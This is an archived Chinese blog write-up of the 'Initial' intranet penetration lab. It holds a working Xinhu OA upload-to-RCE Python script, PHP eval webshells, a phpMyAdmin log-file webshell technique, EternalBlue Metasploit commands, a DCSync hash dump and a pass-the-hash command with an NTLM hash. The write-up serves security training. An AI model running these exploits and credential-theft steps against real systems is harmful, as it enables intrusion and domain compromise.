---
title: Initial
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2024/07/13/Initial
published_at: '2024-07-13'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags: []
summary: 靶标介绍：12345by:https://yunjing.ichunqiu.com/major/detail/1077Initial是一套难度为简单的靶场环境完成该挑战可以帮助玩家初步认识内网渗透的简单流程。该靶场只有一个flag，各部分位于不同的机器上。靶场IP:39.99.254.114
  fscan探针fscan....
license: 版权归原作者所有
content_hash: sha256:88833bfd613ba646be4ea28c7b63272f58b1b413de02d20a76f0a1cbbdd5b372
---

> **原文标题**：Initial
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2024/07/13/Initial>
> **发布日期**：2024-07-13 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 靶标介绍：

```
by:https://yunjing.ichunqiu.com/major/detail/1077
Initial是一套难度为简单的靶场环境
完成该挑战可以帮助玩家初步认识内网渗透的简单流程。
该靶场只有一个flag，各部分位于不同的机器上。
靶场IP:39.99.254.114
```

## fscan探针

`fscan.exe -h 39.99.254.114`

![image-20240713095025538](./images/01.webp)

### tp5.0.23

![image-20240713095110220](./images/02.webp)

```
存在tp.5.0.23RCE
```

TP利用工具 一键getshell

![image-20240713095157853](./images/03.webp)

### flag01

![image-20240713095448561](./images/04.webp)

```
得到低权限用户
mysql 可以进行免密使用
可以使用 mysql 命令暂时获取 root 权限
想要执行其他命令，可以使用 mysql -e 模式
```

`sudo mysql -e '\! find / -name "flag*"'`

![image-20240713095852910](./images/05.png)

![image-20240713100022716](./images/06.png)

```
Congratulations!!! You found the first flag, the next flag may be in a server in the internal network.
flag01: flag{60b53231-
```

### 内网探测

用蚁剑上传fscan工具到/var/www/html

#### 踩坑一

![image-20240713100344555](./images/07.webp)

![image-20240713101550721](./images/08.webp)

![image-20240713101701543](./images/09.webp)

```
start infoscan
trying RunIcmp2
The current user permissions unable to send icmp packets
start ping
(icmp) Target 172.22.1.18     is alive
(icmp) Target 172.22.1.2      is alive
(icmp) Target 172.22.1.15     is alive
(icmp) Target 172.22.1.21     is alive
[*] Icmp alive hosts len is: 4
172.22.1.18:3306 open
172.22.1.21:445 open
172.22.1.2:445 open
172.22.1.18:445 open
172.22.1.18:80 open
172.22.1.21:139 open
172.22.1.2:139 open
172.22.1.18:139 open
172.22.1.21:135 open
172.22.1.2:135 open
172.22.1.18:135 open
172.22.1.15:22 open
172.22.1.15:80 open
172.22.1.2:88 open
[*] alive ports len is: 14
start vulscan
[*] OsInfo 172.22.1.2	(Windows Server 2016 Datacenter 14393)
[+] MS17-010 172.22.1.21	(Windows Server 2008 R2 Enterprise 7601 Service Pack 1)
[*] NetInfo
[*]172.22.1.18
   [->]XIAORANG-OA01
   [->]172.22.1.18
[*] NetInfo
[*]172.22.1.2
   [->]DC01
   [->]172.22.1.2
[*] NetInfo
[*]172.22.1.21
   [->]XIAORANG-WIN7
   [->]172.22.1.21
[*] NetBios 172.22.1.21     XIAORANG-WIN7.xiaorang.lab          Windows Server 2008 R2 Enterprise 7601 Service Pack 1
[*] NetBios 172.22.1.2      [+] DC:DC01.xiaorang.lab             Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.22.1.15        code:200 len:5578   title:Bootstrap Material Admin
[*] WebTitle http://172.22.1.18        code:302 len:0      title:None 跳转url: http://172.22.1.18?m=login
[*] NetBios 172.22.1.18     XIAORANG-OA01.xiaorang.lab          Windows Server 2012 R2 Datacenter 9600
[*] WebTitle http://172.22.1.18?m=login code:200 len:4012   title:信呼协同办公系统
[+] PocScan http://172.22.1.15 poc-yaml-thinkphp5023-method-rce poc1
已完成 14/14
[*] 扫描结束,耗时: 10.969777995s
```

```
172.22.1.2	DC01
172.22.1.21	XIAORANG-WIN7
172.22.1.18	信呼协同办公系统
```

## 内网隧道搭建

### Neo-reGeorg

上传tunnel.php脚本 使用Neo-reGeorg搭建

#### 踩坑二

`python neoreg.py -u http://39.99.254.114/tunnel.php -k liangmo`

![image-20240713104310919](./images/10.png)

直接套用了原模板文件 结果导致密码错误
根据文档重新生成模板文件 然后再次上传

![image-20240713104445273](./images/11.webp)

![image-20240713104912072](./images/12.webp)

![image-20240713105229511](./images/13.webp)

> 感觉 neo创建的隧道不稳定
>
> proxifier做的代理 走电脑全局流量 体验感差

### frp

#### frps.ini

```
[common]
bind_ip = 0.0.0.0
bind_port = 7000
```

#### frpc.ini

```
[common]
server_addr = xxx.xx.xxx.xx
server_port = 7000

[socks5_to_2]
type = tcp
plugin = socks5
remote_port = 8000
```

![image-20240713133108576](./images/14.webp)

上传frp

然后 代理 只通过 SwitchyOmega 和 proxychains 走代理

### 信呼OA方法一

> 参考链接：[代码审计·信呼协同办公系统2.2存在文件上传配合云处理函数组合拳RCE_信呼协同办公系统弱口令-CSDN博客](https://blog.csdn.net/solitudi/article/details/118675321)

![image-20240713105323691](./images/15.webp)

```
admin:admin123
```

![image-20240713110308717](./images/16.webp)

![image-20240713111430344](./images/17.webp)

```
import requests

session = requests.session()

url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'

data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',
    'adminpass': 'YWRtaW4xMjM=',
    'yanzm': ''
}

r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open('1.php', 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']

url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'

r = session.get(url3)
r = session.get(url_pre + filepath)
print(r.text)
print(url_pre + filepath)
```

```php
<?=eval($_POST[8]);
//1.php ?>
```

![image-20240713150624892](./images/18.webp)

#### 踩坑三

```
我一开始写的一句话木马是
<?php @eval($_POST[8]);?>
```

![image-20240713150735800](./images/19.webp)

但是 好像不解析 连接失败

```php
<?=eval($_POST[8]);
```

![image-20240713150947040](./images/20.webp)

蚁剑设置代理即可成功连接

#### 踩坑四

proxychains代理设置socks5
我没有把socks4删掉
故是走socks4代理 使得exp没有发包成功

![image-20240713152544591](./images/21.webp)

![image-20240713152720983](./images/22.webp)

删除 再添加 即可 走socks5 从而连接进内网 进行发包

### 信呼OA方法二

> 参考链接：[春秋云镜 Initial - DemoCTFer - 博客园 (cnblogs.com)](https://www.cnblogs.com/democtfer/p/18262627/spring-and-autumn-cloud-mirror-initial-zwd5ss)

> 由于flag03处没有理解透彻 想回顾复盘一下 结果frp处代理又卡了挺久
> 参考大佬wp 看到了 phpmyadmin 日志getshell 并尝试着getshell

![image-20240816021632373](./images/23.webp)

![image-20240816022213624](./images/24.webp)

存在弱口令root/root

第一步执行`show variables like 'general%';`查看是否开启日志以及存放的日志位置

![image-20240816022340115](./images/25.webp)

第二步`set global general_log = ON;`开启日志

![image-20240816022518806](./images/26.webp)

第三步`set global general_log_file`设置日志保存位置

![image-20240816023011618](./images/27.webp)

#### 踩坑五

```
路径最好写成
set global general_log_file='C:\\phpStudy\\PHPTutorial\\www\\webshell.php';
因为 \ 容易转义字符
set global general_log_file='C:\phpStudy\PHPTutorial\www\webshell.php';
```

![image-20240816024650303](./images/28.webp)

```
\ 转义了字符 故\\防止转义
```

![image-20240816024907973](./images/29.webp)

第四步写入webshell

`SELECT '<?php @eval($_POST[8]);?>'；`

![image-20240816023130833](./images/30.webp)

![image-20240816024343096](./images/31.webp)

成功getshell

![image-20240816025216275](./images/32.webp)

![image-20240816025439687](./images/33.webp)

```
查看phpmyadmin rockxinhu数据库 xinhu_admin 可以查到用户名以及密码
从而亦可得到admin admin123
```

方法一、方法二都可getshell 后面皆是蚁剑设置代理连接寻找flag02

### flag02

flag在C:/Users/Administrator/flag/flag02.txt

![image-20240713140520346](./images/34.webp)

```
flag02: 2ce3-4813-87d4-
Awesome! ! ! You found the second flag, now you can attack the domain controller.
```

```
proxychains msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set payload windows/x64/meterpreter/bind_tcp_uuid
set RHOSTS 172.22.1.21
exploit
```

```
load kiwi

kiwi_cmd "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit  # 导出域内所有用户的信息(包括哈希值)
```

![image-20240713142814653](./images/35.webp)

### flag03

```
proxychains crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

![image-20240713143047772](./images/36.webp)

```
flag03: e8f88d0d43d6}
Unbelievable! ! You found the last flag, which means you have full control over the ent
```

```
flag{60b53231-2ce3-4813-87d4-e8f88d0d43d6}
```
